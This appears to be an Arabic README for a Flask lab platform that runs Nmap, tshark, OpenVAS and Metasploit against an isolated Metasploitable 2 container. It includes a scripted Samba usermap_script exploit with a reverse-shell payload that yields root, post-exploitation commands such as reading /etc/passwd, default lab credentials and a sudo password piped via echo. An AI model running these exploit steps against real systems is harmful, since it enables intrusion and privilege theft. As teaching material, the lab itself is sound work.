# CyberLab Live — منصة العرض الحيّة

**Case 1 — Legacy File Server · FTP · SMB/Samba · Telnet**

منصة ويب محلية مبنية بـ Flask، تشغّل الأدوات الأمنية **الحقيقية** المستخدمة في المشروع
(Nmap · tshark/Wireshark · OpenVAS/GVM عبر GMP · Metasploit عبر PTY) داخل شبكة المعمل
المعزولة `172.28.0.0/24`، وتعرض مخرجاتها لحظيًا في واجهة عربية RTL داكنة.

> لا يوجد في هذه المنصة أي محاكاة أو بيانات مُخزّنة مسبقًا: كل سطر طرفية، وكل حزمة،
> وكل نتيجة فحص تُنتَج في لحظة التنفيذ من الأدوات المثبّتة على الجهاز.

---

## 1. البنية العامة

```
┌──────────────────────────── المتصفح ────────────────────────────┐
│  http://127.0.0.1:8080   (عربي RTL — sidebar 6 تبويبات)         │
│  Overview · Nmap · Wireshark · OpenVAS · Metasploit · Reports  │
└───────────────▲────────────────────────────────────────────────┘
                │ HTTP + SSE (بثّ مباشر)
┌───────────────┴──────────────── Flask (platform/server.py) ────┐
│  يعمل root — يملك صلاحيات SYN scan / tshark / systemctl        │
│                                                                 │
│  Nmap ─────── subprocess.argv (قائمة أوامر آمنة) → runs/nmap/   │
│  Capture ──── tshark -i <bridge> -w /tmp/... → runs/pcap/       │
│  Traffic ──── ftplib / socket / urllib إلى 172.28.0.10          │
│  OpenVAS ──── runuser -u _gvm -- gvm-cli … /run/gvmd/gvmd.sock │
│  Metasploit ─ PTY بمستخدم kali (uid 1000) → msfconsole -q       │
└───────────────┬────────────────────────────────────────────────┘
                │
   Docker bridge labnet: 172.28.0.1 (Kali) ──▶ 172.28.0.10 (ms2)
   GVM services: redis-server · ospd-openvas · notus-scanner · gvmd · gsad
```

| المكوّن | المسار | الدور |
|---|---|---|
| الخادم | `platform/server.py` | Flask + كل منطق الأدوات والبثّ والحماية |
| الواجهة | `platform/templates/index.html` | صفحة واحدة، 6 تبويبات، SVG icons |
| التنسيق | `platform/static/app.css` | تصميم داكن RTL + خطوط Tajawal محلية |
| المنطق الأمامي | `platform/static/app.js` | جلب البيانات، SSE، الطرفية، التقارير |
| الخطوط | `platform/static/fonts/` | Tajawal Regular/Bold/ExtraBold (محلية بلا إنترنت) |
| المخرجات الحيّة | `platform/runs/{nmap,pcap,msf}/` | ملفات كل تشغيل حقيقي |
| المشغّل | `start_live_demo.sh` | رفع صلاحية تلقائي (sudo) ثم تشغيل الخادم |

### الأدوار والصلاحيات

- **الخادم نفسه يعمل بصلاحيات root** (عبر `start_live_demo.sh`): Nmap SYN، التقاط tshark،
  وإدارة خدمات systemd تحتاج صلاحيات عليا.
- **msfconsole يُشغَّل دائمًا بمستخدم `kali` (uid/gid 1000)** داخل PTY عبر `os.setuid`،
  ليطابق جلسة الأدلة الأصلية ولا يعمل بأوامر root.
- **أوامر GVM تُنفَّذ عبر** `/usr/sbin/runuser -u _gvm -- gvm-cli …` على
  `/run/gvmd/gvmd.sock`، بنفس المسار الموثّق في التقرير.

---

## 2. التشغيل

```bash
cd ~/cyberlab
./start_live_demo.sh
```

ثم افتح المتصفح على: **http://127.0.0.1:8080**

- كلمة مرور sudo الافتراضية في السكربت: `kali` — يمكن تغييرها عبر `SUDO_PASS=... ./start_live_demo.sh`.
- المنفذ والعنوان: `PORT=8080` و`HOST=127.0.0.1` (متغيرات بيئة اختيارية).
- للإيقاف: `Ctrl+C` في الطرفية، أو:

```bash
echo kali | sudo -S fuser -k 8080/tcp
```

### ما يحدث عند الإقلاع (`startup_init`)

1. **`ensure_ms2()`** — يتأكد أن حاوية `ms2` تعمل، ويشغّلها عبر `docker start ms2` إن لزم،
   ثم ينتظر جهوزية المنفذ 21/22 على `172.28.0.10` (حتى ~20 ثانية).
2. **`ensure_gvm()`** — يتأكد من `postgresql` ثم services الخمسة
   (`redis-server`, `ospd-openvas`, `notus-scanner`, `gvmd`, `gsad`)، وينتظر ظهور socket الخاص بـ gvmd.
3. **`MSF.start()`** — ينظّف أي `msfconsole` يتيم (انظر الحارس الأمني) ثم يفتح PTY جديدًا
   بمستخدم `kali` ويبدأ بثّ المخرجات عبر SSE.

### المتطلبات

| المتطلب | ملاحظة |
|---|---|
| Flask (`python3 -m flask`) | مثبت في Kali |
| Nmap 7.x + NSE scripts | لفحوص `vsftpd` و`samba` |
| tshark/Wireshark 4.x | التقاط وتحليل PCAP |
| Docker + حاوية `ms2` على `labnet` | الهدف Metasploitable 2 — `172.28.0.10` |
| GVM 26.x + خدمات systemd | `gvmd.sock` + `gvm-cli` + مستخدم `_gvm` |
| Metasploit Framework | `/usr/bin/msfconsole` بمستخدم `kali` |
| Selenium + Chromium | اختياري — فقط لتوليد تقارير PDF خارج المنصة |

---

## 3. التبويبات وما تفعله فعليًا

### 3.1 نظرة عامة

- حالة الهدف اللحظية: فحص TCP على المنافذ 21/22/23/80/139/445 و1524.
- حالة خدمات GVM والـ socket والمهمة الأساسية.
- حالة جلسة msfconsole وحالة الالتقاط.
- بطاقات تنقّل سريعة إلى الأدوات + خطة العرض المقترحة (~10 دقائق).

### 3.2 Nmap

6 فحوصات جاهزة (تُعرض الأوامر كما هي):

| المعرّف | الفحص | الزمن التقريبي |
|---|---|---|
| `discover` | `-sn 172.28.0.0/24` (ARP/Ping sweep) | 4 ث |
| `quick` | `-sS -sV --top-ports 50 -T4` | 10–25 ث |
| `case1` | `-sS -sV -sC -p 21,22,23,25,80,139,445` | 20–40 ث |
| `vsftpd` | `-p 21 --script ftp-vsftpd-backdoor` → `uid=0(root)` | 2 ث |
| `samba` | `-p 139,445 --script smb-os-discovery` | 3 ث |
| `full` | `-sS -sV -sC -O -p- -T4 --version-light --stats-every 5s` | 96 ث |

- **أمر مخصص**: يُمرَّر عبر `validate_nmap_args()` (انظر الحارس الأمني).
- **البثّ**: Server-Sent Events من `/api/nmap/stream/<run_id>` سطرًا بسطر.
- **الاستخراج**: تحليل حيّ لأسطر `Nmap scan report` و`port/proto state service version`
  لعرض جدول المنافذ وشارات المضيفين.
- **الحفظ**: كل تشغيل يُكتب في `platform/runs/nmap/nmap_live_<stamp>_<id>.txt` مع الأمر في أعلاه.
- **السجل**: آخر 8 ملفات من `runs/nmap` مع رابط تنزيل.
- **الإيقاف**: `POST /api/nmap/stop` يرسل SIGTERM للعملية الجارية.

### 3.3 Wireshark / tshark

- **بدء الالتقاط** (`POST /api/capture/start`):
  - يكتشف واجهة الجسر تلقائيًا من `ip -o -4 addr show` (السطر الذي يحمل `172.28.0.1`).
  - يشغّل عمليتَي tshark: واحدة تحفظ `-w /tmp/cyberlab_live_<stamp>.pcap -q`،
    وأخرى تبثّ حقول الحزم (`frame.number`, `frame.time_relative`, `ip.src`, `ip.dst`,
    `_ws.col.Protocol`, `frame.len`, `_ws.col.Info`) بتقسيم `~` و`-l` لبثّ فوري.
  - **لماذا `/tmp`؟** لأن tshark يتنازل عن صلاحيات root بعد فتح واجهة الالتقاط ولا يستطيع
    الكتابة داخل `/home/kali` (صلاحيات 700). عند الإيقاف يُنقل الملف إلى
    `platform/runs/pcap/live_<stamp>.pcap` بصلاحيات 644 ومالك `kali`.
- **الحزم المباشرة**: جدول حيّ يُحدَّث كل ~1.2 ثانية؛ عند الإيقاف تُسحب أي صفوف أخيرة
  قبل عرض التحليل. ملاحظة الواجهة توضّح أن العدد النهائي المعتمد هو عدد حزم ملف PCAP.
- **مولّد حركة حقيقي** (أزرار داخل التبويب):
  - **جلسة FTP**: اتصال `ftplib` فعلي إلى 21 باسم `msfadmin/msfadmin` ثم `LIST` و`QUIT`.
  - **جلسة Telnet**: اتصال TCP إلى 23، إرسال بيانات الدخول ثم `id; uname -a; exit`.
  - **طلبات HTTP**: `GET /` و`GET /mutillidae/` إلى المنفذ 80.
  - **فحص Nmap سريع**: `nmap -sS --top-ports 20 -T4 172.28.0.10`.
- **التحليل عند الإيقاف** (`analyze_pcap` عبر tshark):
  - عدد الحزم، المدة، حجم الملف، الواجهة، المحادثات TCP (`-z conv,tcp`)،
    توزيع البروتوكولات (`-z io,phs`).
  - **البيانات الصريحة**: استخراج أوامر FTP (USER/PASS/LIST…) من الحقول، ومحتوى
    جلسة Telnet، وطلبات HTTP.
  - **Follow TCP Stream**: قائمة streams مع زر استخراج المحادثة عبر
    `tshark -q -z follow,tcp,ascii,<n>`.
  - **Display Filter**: تطبيق فلتر Wireshark مباشر عبر `-Y` مع عدّاد نتائج
    وأوامر جاهزة (`ftp.request.command`, `telnet`, `http.request`, SYN).
- **Wireshark GUI**: زر يفتح `/usr/bin/wireshark -i <bridge> -k` بمستخدم `kali`
  على `DISPLAY=:0.0` (يتطلب جلسة رسومية).
- **سجل الالتقاطات**: قائمة ملفات `runs/pcap/live_*.pcap` مع الحجم والتنزيل.

### 3.4 OpenVAS / GVM

- **الحالة** (`/api/openvas/status`): حالة الخدمات الخمس + socket، المهمة الأساسية
  `CyberLab - Full and Fast` وتقريرها، ومهمة العرض `CyberLab Live Scan`.
- **النتائج** (`/api/openvas/results`): تقرير المهمة الأساسية
  (`6d5830ba-2e4c-43c1-88b0-4af468fef7cf`) — 160 نتيجة في التقرير، 159 صفًا فريدًا
  بعد إزالة التكرار (حد أقصى 250 نتيجة مستخرجة). تُعرض:
  - 5 بطاقات خطورة (Critical/High/Medium/Low/Log) من أعداد التقرير الأصلية.
  - فلاتر بعدّادات مشتقّة من النتائج المحمّلة (159) مع توضيح الفرق عن إجمالي التقرير (160).
  - بحث بالاسم/CVE/المنفذ/العائلة (مثل `vsftpd` → 3 نتائج).
- **بدء فحص حيّ** (`POST /api/openvas/scan/start`):
  - يعيد استخدام مهمة `CyberLab Live Scan` (`c0819dba-ed8c-48d6-8e03-c896f334899c`)
    أو ينشئها بـ GMP إن لم تكن موجودة (نفس الهدف والمكوّن `Full and fast` والماسح الافتراضي).
  - يرسل `<start_task>` حقيقيًا عبر GMP. المهمة تمر بـ `Requested` ثم `Running` خلال
    ~20–30 ثانية (انتظار المجدول). الفحص الكامل يستغرق ~41 دقيقة، لذا يُكتفى بالتحقق من
    حالة `Running` ثم الضغط على **إيقاف الفحص**.
  - **المهمة الأساسية وتقريرها الـ160 لا تُعدَّلان أبدًا** — كل الفحص الحيّ في مهمة منفصلة.
- **إيقاف الفحص** (`POST /api/openvas/scan/stop`): يرسل `<stop_task>`، ثم يتحقق من حالة
  المهمة بعد التحديث ويعتمد الحالة الفعلية (`Stopped`) ولو أعاد GVM استجابة 400 متأخرة.
  الإيقاف يعمل بكفاءة بعد وصول الحالة إلى `Running`.

### 3.5 Metasploit

- **طرفية حقيقية**: `msfconsole -q` داخل PTY (`pty.fork()` + `os.setuid(1000)`)، تُقرأ
  مخرجاته بخيط قراءة وتُنظَّف من أكواد ANSI (`clean_term`) ثم تُبثّ عبر SSE من
  `/api/msf/stream` وتُسجَّل أيضًا في `runs/msf/live_msf_<stamp>.log`.
- **السيناريو الموجّه** (`POST /api/msf/demo`) — ~20 ثانية:
  1. `use exploit/multi/samba/usermap_script`
  2. `set RHOSTS 172.28.0.10` · `set LHOST 172.28.0.1` · `set LPORT 4445` · `set PAYLOAD cmd/unix/reverse`
  3. `run` ثم انتظار `session 1 opened` (وإرسال `sessions -i 1` إن عاد msfconsole لمحثّه)
  4. `id` → `uid=0(root) gid=0(root)` ثم `hostname` → `metasploitable`
- **بعد النجاح**: الجلسة تبقى مفتوحة؛ يمكن كتابة أي أمر في الحقل أو استخدام الأزرار السريعة
  (`whoami`, `uname -a`, `ls /`, `cat /etc/passwd`, `exit`…). `exit` يخرج من جلسة root
  ويعيد إلى msfconsole.
- **إعادة التشغيل** (`POST /api/msf/restart`): جلسة جديدة جاهزة خلال ~5–8 ثوانٍ.
- **المراقبة**: حالة الجلسة (`ready` / `booting` / `session` / `off`) و`uptime` عبر `/api/msf/status`.

### 3.6 التقارير

- بطاقات لكل التسليمات: التقرير النهائي (PDF + HTML تفاعلي)، تقرير Nmap المستقل،
  تقرير Wireshark المستقل، تقرير OpenVAS، تقرير Metasploit المستقل، العرض التقديمي
  (PPTX/HTML/ملاحظات المتحدث)، والأدلة الخام (XML/PCAP/CSV/سجلات).
- تُقدَّم الملفات عبر `/files/<path>` من مجلدات المشروع المسموحة فقط.

---

## 4. واجهة HTTP (API)

| الطريقة | المسار | الوظيفة |
|---|---|---|
| GET | `/` | صفحة المنصة (RTL) |
| GET | `/api/status` | حالة الهدف، الجسر، Docker، GVM، MSF، الالتقاط |
| POST | `/api/lab/ensure` | تجهيز الهدف + خدمات GVM + msfconsole (خيط خلفي) |
| GET | `/api/nmap/presets` | قائمة الفحوصات الجاهزة وأوامرها |
| POST | `/api/nmap/run` | تشغيل فحص جاهز أو أمر مخصص (بعد التحقق) |
| GET | `/api/nmap/stream/<id>` | بثّ أسطر Nmap (SSE) |
| POST | `/api/nmap/stop` | إيقاف الفحص الجاري |
| GET | `/api/nmap/history` | آخر ملفات مخرجات Nmap |
| GET | `/api/nmap/file/<name>` | تنزيل ملف مخرجات Nmap |
| POST | `/api/capture/start` | بدء التقاط tshark على جسر labnet |
| POST | `/api/capture/stop` | إيقاف الالتقاط، نقل PCAP، وتحليلُه |
| GET | `/api/capture/state?since=N` | الحزم الحيّة الجديدة + الإجمالي |
| GET | `/api/capture/history` | ملفات PCAP المحفوظة |
| GET | `/api/pcap/<name>` | تنزيل PCAP |
| POST | `/api/capture/follow` | استخراج TCP stream |
| POST | `/api/capture/filter` | تطبيق Display Filter |
| POST | `/api/traffic/ftp` | توليد جلسة FTP حقيقية |
| POST | `/api/traffic/telnet` | توليد جلسة Telnet حقيقية |
| POST | `/api/traffic/http` | توليد طلبات HTTP حقيقية |
| POST | `/api/traffic/scan` | تشغيل فحص Nmap سريع لتوليد حركة |
| POST | `/api/wireshark/gui` | فتح Wireshark الرسومي (جلسة X) |
| GET | `/api/openvas/status` | حالة GVM والمهام |
| GET | `/api/openvas/results` | نتائج التقرير الأساسي (حتى 250 فريدة) |
| POST | `/api/openvas/scan/start` | بدء فحص حيّ في مهمة `CyberLab Live Scan` |
| POST | `/api/openvas/scan/stop` | إيقاف الفحص الحي |
| GET | `/api/msf/status` | حالة جلسة msfconsole |
| POST | `/api/msf/start` | بدء msfconsole إن لم تكن تعمل |
| POST | `/api/msf/restart` | إعادة تشغيل جلسة msfconsole |
| POST | `/api/msf/demo` | تشغيل السيناريو الموجّه كاملًا |
| POST | `/api/msf/input` | إرسال أمر إلى msfconsole/جلسة root |
| GET | `/api/msf/stream` | بثّ مخرجات msfconsole (SSE) |
| GET | `/files/<path>` | تقديم ملفات التقارير والأدلة من مجلدات مسموحة |

---

## 5. الحارس الأمني والضوابط

| الضابط | التنفيذ |
|---|---|
| **الاستماع المحلي فقط** | `HOST=127.0.0.1` افتراضيًا — لا واجهة شبكة خارجية |
| **هدف ثابت** | `TARGET=172.28.0.10` و`LAB_NET=172.28.0.0/24` كثوابت في الخادم |
| **التحقق من وسائط Nmap** | `validate_nmap_args()`: يرفض `; & | ` $ < > \n " ' \`، يحدّ الطول بـ400 حرف، يمنع `-o*`/`--resume`/`--append-output`، ويسمح فقط بعناوين `172.28.0.10` أو `172.28.0.0/24` — أي عنوان آخر يُرفض برسالة عربية واضحة |
| **بلا shell** | كل الأوامر تُنفَّذ عبر قوائم `subprocess` (`argv`) وليس `shell=True`؛ أمر Nmap المخصص يُقسَّم بـ `shlex.split` |
| **حدود الملفات** | تقديم الملفات عبر `/files/` مقصور على: `scans, pcap, openvas, logs, report, presentation, evidence, deliverables`؛ رفض `..` والمسارات المطلقة والتحقق بـ `resolve().relative_to(ROOT)` |
| **GVM بصلاحية منفصلة** | `gvm-cli` يعمل بمستخدم `_gvm` عبر `runuser` على socket محلي فقط |
| **Metasploit غير جذري** | PTY يُشغَّل بمستخدم `kali` (1000:1000) ولا يعمل كـ root |
| **تنظيف العمليات اليتيمة** | `_kill_orphan_msf()` عند بدء الخادم ينهي أي `msfconsole` بمستخدم kali و`PPID=1` (بقايا قتل مفاجئ للمنصة) قبل فتح جلسة جديدة |
| **فصل مهام OpenVAS** | الفحص الحيّ في مهمة `CyberLab Live Scan` منفصلة تمامًا عن المهمة الأساسية وتقريرها |
| **حدود التشغيل** | حفظ سجل Nmap محدود بآخر 12 جلسة في الذاكرة، وصفوف الحزم الحيّة محدودة (20,000 صف) لتجنّب استهلاك الذاكرة |
| **إيقاف نظيف** | إيقاف الالتقاط ينتظر خيط القراءة ويغلق المقابض ويحذف ملف `/tmp` المؤقت بعد النقل |

### ملاحظات أمنية مهمة

- المنصة **أداة معملية محلية** ولا تحتوي مصادقة مستخدمين؛ لا تعرضها على `0.0.0.0`
  أو شبكة غير موثوقة.
- الخادم يعمل root لأن الأدوات تحتاج ذلك؛ شغّله فقط على جهاز المعمل المخصص.
- بيانات اعتماد GVM تُقرأ من متغيري البيئة `GVM_USER` و`GVM_PASS`؛ ضع `GVM_PASS` في
  `platform/.env` (غير مرفوع إلى Git) وسيقوم `start_live_demo.sh` بتحميله تلقائيًا.
  المستخدم الافتراضي `admin` ويمكن تغييره عبر `GVM_USER`.
- بعد كل التشغيل تبقى ملفات حقيقية في `platform/runs/` (سجلات Nmap/PCAP/MSF) —
  يمكن حذفها يدويًا عند الرغبة في تنظيف مساحة العرض.

---

## 6. استكشاف الأخطاء

| العَرَض | السبب المحتمل | الحل |
|---|---|---|
| `platform` لا يفتح | الخادم متوقف أو المنفذ مشغول | `echo kali \| sudo -S fuser -k 8080/tcp` ثم `./start_live_demo.sh` |
| شارة الهدف «غير متصل» | حاوية `ms2` متوقفة | `/api/lab/ensure` من الواجهة أو `docker start ms2` |
| GVM «غير جاهز» | إحدى الخدمات متوقفة | زر التحديث / `ensure_gvm()` أو `systemctl start gvmd` |
| OpenVAS يبقى `Requested` | مجدول OSPd لم يلتقط المهمة بعد | انتظر 20–30 ثانية؛ لا تضغط إيقاف قبل `Running` |
| فحص OpenVAS الحي يستغرق طويلًا | المسح الكامل ~41 دقيقة | أوقفه بعد التحقق من `Running` (التقرير الأساسي محفوظ) |
| msfconsole «جارٍ الإقلاع» | الإقلاع يستغرق ~5–12 ثانية | انتظر؛ أو زر «إعادة تشغيل الجلسة» |
| التقاط بلا حزم | لا حركة على الجسر | استخدم أزرار «مولّد حركة حقيقي» بعد بدء الالتقاط |
| ملف PCAP غير موجود | فشل التقاط أو `/tmp` | تحقق من `runs/pcap/*.live.log` وسجل الخادم `/tmp/platform.log` |
| فشل تجهيز msfconsole بعد قتل مفاجئ | جلسة يتيمة | أعد تشغيل المنصة — `_kill_orphan_msf()` ينظّفها تلقائيًا |

---

## 7. ملفات التشغيل الحيّة

```
platform/runs/
├── nmap/   nmap_live_<YYYYMMDD_HHMMSS>_<id>.txt   ← مخرجات كل فحص حقيقي
├── pcap/   live_<YYYYMMDD_HHMMSS>.pcap           ← ملف الالتقاط المحفوظ
│           live_<stamp>.save.log / .live.log     ← سجلات tshark
└── msf/    live_msf_<YYYYMMDD_HHMMSS>.log        ← مخرجات كل جلسة msfconsole
```

هذه الملفات مولّدة أثناء العرض وليست جزءًا من الأدلة الأصلية للمشروع
(الأدلة الأصلية في `scans/`, `pcap/`, `openvas/`, `logs/`).
